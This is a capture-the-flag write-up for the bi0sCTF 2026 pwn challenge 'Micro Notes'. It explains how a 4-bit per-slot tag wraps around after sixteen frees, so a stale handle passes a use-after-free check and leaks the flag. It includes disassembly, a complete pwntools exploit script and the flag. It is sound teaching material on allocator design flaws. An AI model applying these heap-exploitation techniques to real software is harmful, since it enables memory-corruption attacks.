# Micro Notes

**Event:** bi0sCTF 2026
**Category:** Pwn
**Flag:** `bi0sctf{kSMfyrb+a3cS9sTfKkfoww==}`

---

## Summary

A small notebook app that replaces the glibc allocator with a hand-written one living
on top of a single `mmap` arena. To defend against use-after-free it keeps a per-pointer
"tag" that the free path bumps and the read path re-checks. The tag is four bits wide and
is stored per slot, and the menu handler that deletes a note never clears the slot's
pointer. Freeing the same chunk sixteen times wraps its tag back to the value a stale
handle still carries, so an old pointer to a freed chunk is accepted again. From there the
app's own "Sync" feature hands us the flag: it allocates a chunk, copies a global buffer
holding the flag into it, and throws the handle away while we still hold a valid one.

## Recon

The handout is a single binary plus a `Dockerfile` and `entrypoint.sh`:

```
Dockerfile   ubuntu:24.04 + socat
entrypoint   echo "$FLAG" > /home/ctf/flag.txt; chmod 440; socat ... EXEC:/home/ctf/chall
```

so the service forks the binary per connection and the flag sits in `/home/ctf/flag.txt`
(not readable to us), then gets read into the process at startup.

`chall` is PIE, full RELRO, canary, NX, and built with CET (`IBT`, `SHSTK`), and it is
**not stripped**, which hands over the whole design for free:

```
$ nm chall | grep -E 'T |b ' | sort
0000000000001220 T main
0000000000001550 T add_note
00000000000016b0 T edit_note
0000000000001800 T read_note
0000000000001900 T delete_note
00000000000019b0 T sync_note
0000000000001bc0 T tagcheck
0000000000001ed0 T tagmalloc
00000000000020a0 T tagfree
0000000000001c40 T add_chunk
0000000000001ce0 T combino
0000000000001de0 T get_heeped
0000000000001a60 t my_sbrk
00000000000050e0 b notes
0000000000005080 b flag
0000000000005060 b synced
00000000000051a0 b slot_array
```

Two things jump out. There is a custom allocator (`my_sbrk`, `get_heeped`, `tagmalloc`,
`tagfree`, `combino`) and there is a `flag` global in `.bss` next to the `notes` array.
The menu:

```
1. Add Note   2. Edit Note   3. Read Note   4. Delete Note   5. Exit   6. Sync
```

`notes` is an array of 20 pointers; every handler validates the index against `0x13`, so
indices 0 through 19 are in range.

## The allocator and its guard

From `tagmalloc` the model is straightforward. There is one arena obtained by `mmap`, and
`my_sbrk` carves a bump pointer out of it. Every chunk carries an 8-byte header before the
user pointer `p`:

- `size` at `p-8`, low bit = in-use flag
- `prev_size` at `p-0x10`

Freed chunks go on a doubly-linked free list (`fd` at `p+0`, `bk` at `p+8`), `add_chunk`
splits a chunk when the remainder is larger than `0x80`, and `combino` coalesces with the
next chunk when it is free. A `0x50` request is rounded up to a `0x60` size class.

The "secure" part is a fixed table `slot_array` of 60 entries, each 16 bytes: a pointer and
a one-byte tag. `tagmalloc` returns a **tagged pointer**, the tag in the top nibble:

```c
// tagmalloc, tail
slot = slot_lookup(chunk);      // find/create the slot for this address
tag  = slot->tag;               // read the slot's current tag byte
return (tag << 0x3c) | chunk;   // pack it into the high nibble
```

`tagcheck` and `tagfree` strip the top nibble to get the real address, look the address up
in `slot_array`, and compare the stored tag byte against the tags embedded in the handle.
Mismatch prints `UAF detected!` and exits. `tagfree` is where the counter moves:

```asm
; tagfree, after validation
movzx eax, byte [rsi+8]    ; eax = current tag
add   eax, 1
and   eax, 0xf             ; new tag = (tag + 1) & 0xf
mov   byte [rsi+8], al     ; store it back
```

So the tag is a 4-bit generation counter, held per slot, incremented on every free.

## The bug

Two decisions turn the guard into a liability.

First, `delete_note` never clears the handle:

```asm
; delete_note
mov  eax, [rsp+4]          ; index (checked <= 0x13)
lea  rdx, [rip+notes]
mov  rdi, [rdx+rax*8]      ; notes[idx], the tagged pointer
call tagfree               ; free it ...
                           ; ... and return. notes[idx] is left untouched.
```

So after a delete, `notes[idx]` still holds a valid-looking tagged pointer to a chunk that
is now on the free list.

Second, the tag is **per slot**, not per allocation. It authenticates "address + tag", and
the tag for a given address only ever moves forward one step per free. A handle that
carries tag `t` is accepted whenever the slot's current tag byte is `t`. Since the space is
four bits, the tag cycles 0..15. Free the same chunk sixteen times and the counter lands
back on the value the stale handle already has, and `tagcheck` happily validates it.

Getting the chunk to be reused by our own operations is trivial: `add_note` calls
`tagmalloc(0x50)` and, as long as that one freed `0x60` chunk is the only fitting free
block, first-fit returns it every time. So:

1. `add(0, "AAAA")` allocates chunk `A` at `notes[0]`, slot tag 0, handle `A|0`.
2. `delete(0)` frees it, slot tag becomes 1. `notes[0]` still reads `A|0`.
3. Fifteen rounds of `add(1, ...)` / `delete(1)` reuse `A` and bump the tag on each free:
   1 -> 2 -> ... -> 16 -> 0. After this, `A` is on the free list with slot tag 0, and
   `notes[0] == A|0` is once again tag-valid.
4. `sync()`.

`sync_note` is the giveaway:

```asm
; sync_note
cmp   dword [rip+synced], 0
jne   already            ; one-shot
mov   dword [rip+synced], 1
mov   edi, 0x50
call  tagmalloc          ; <- returns A (first fit)
movdqa xmm0, [rip+flag]      ; the flag lives at 0x5080
movups [rax],   xmm0
movdqa xmm1, [rip+flag+0x10]
movups [rax+0x10], xmm1
... five 16-byte copies total ...
```

It allocates 0x50 bytes, copies the global `flag` buffer (0x50 bytes) into it, and discards
the returned handle. Because `sync` runs right after step 3, `tagmalloc` returns `A`, and
the flag is written into the exact chunk our stale `notes[0]` points at.

5. `read(0)` validates `A|0` through `tagcheck` and then does a raw `write(1, ptr, 0x50)`:

```asm
; read_note
mov  rdi, [rbp+rax*8]      ; notes[idx]
call tagcheck              ; passes now
mov  edx, 0x50
mov  edi, 1
mov  rsi, rax
call write                 ; dumps the flag
```

The flag lands in the socket.

There is no libc dependency anywhere in the chain and no ASLR dependence: the allocator is
deterministic and every address involved is one we allocated ourselves. The whole thing is
just a stale handle, sixteen frees, and the app's own copy-the-flag primitive.

## Dead ends

My first read was that the tag scheme actually worked. The names `tagcheck`/`tagfree` and
the `UAF detected!` string make it look like a real mitigation, so I spent a while hunting
for a bug elsewhere: the `edit_note` path, an off-by-one in the index check, the split in
`tagmalloc`. None of those panned out, because the intended bug is not a memory-safety
error in the allocator at all. It is the handle discipline around it.

I also reached for the classic unlink first, corrupting the `fd`/`bk` of the freed chunk
to get an arbitrary write. That works, since the free-list insert and `combino` are
attacker-influenced, but there is no need for it. Once I noticed `sync_note` copying `flag`
into a fresh `0x50` allocation, the shortest path became "make that allocation land on a
chunk I still hold a valid handle to". The sixteen-free wrap is just the cheapest way to
force the tag comparison to succeed; the same UAF also gives a heap leak (reading a free
chunk's `fd`/`bk`) and, by editing those pointers, the unlink write, if you want to do it
the long way.

One detail that briefly looked like a problem: `tagmalloc` zeroes the chunk it hands back
(`memset(chunk, 0, size-0x10)`). That runs before `sync` copies the flag in, so it does not
matter, because the flag is written last.

## Exploit

The final script drives the menu, does the sixteen frees, syncs, and greps the leak:

```python
from pwn import *

io = remote(HOST, PORT) if args.REMOTE else process('./chall', cwd='.')

def add(idx, data):
    io.sendlineafter(b'>>', b'1')
    io.sendlineafter(b'Enter index:', str(idx).encode())
    io.sendlineafter(b'Enter note:', data)

def delete(idx):
    io.sendlineafter(b'>>', b'4')
    io.sendlineafter(b'Enter index:', str(idx).encode())

def read(idx):
    io.sendlineafter(b'>>', b'3')
    io.sendlineafter(b'Enter index:', str(idx).encode())
    io.recvuntil(b'content> ')
    return io.recv(0x50)

def sync():
    io.sendlineafter(b'>>', b'6')

add(0, b'AAAA')          # chunk A, slot tag 0, notes[0] = A|0
delete(0)                # tag -> 1, notes[0] keeps A|0

for _ in range(15):      # tag 1 -> ... -> 0 (mod 16); A ends free, handle valid
    add(1, b'BBBB')
    delete(1)

sync()                   # tagmalloc(0x50) returns A and copies `flag` into it
leak = read(0)           # tagcheck(A|0) passes; write(1, A, 0x50)
print(re.search(rb'bi0sctf\{[^}]*\}', leak).group(0).decode())
```

I ran it against the shipped binary with a local `flag.txt`, and against a build of the
shipped `Dockerfile` (Ubuntu 24.04, socat front end) to make sure it behaved the same on
the container's glibc rather than only on my host. Both printed the flag from the same
sixteen-free sequence.

```
[+] FLAG: bi0sctf{kSMfyrb+a3cS9sTfKkfoww==}
```

## Flag

```
bi0sctf{kSMfyrb+a3cS9sTfKkfoww==}
```

## Notes

- The tag's real defect is conceptual: it identifies a slot (an address), not an
  allocation. Even without the four-bit wraparound, any stale handle whose tag happens to
  agree with the slot is accepted, so the guard only raises the cost of a use-after-free
  rather than preventing one. The sixteen-free cycle is the deterministic way to make it
  agree.
- `delete_note` leaving `notes[idx]` non-NULL is the other half. Clearing the handle on
  free, or keying the tag to the allocation and not the address, would have killed this.
- `sync` is a one-shot (`synced` guard), so the copy-the-flag primitive is available
  exactly once per connection. That is enough; there is no need to re-trigger it.
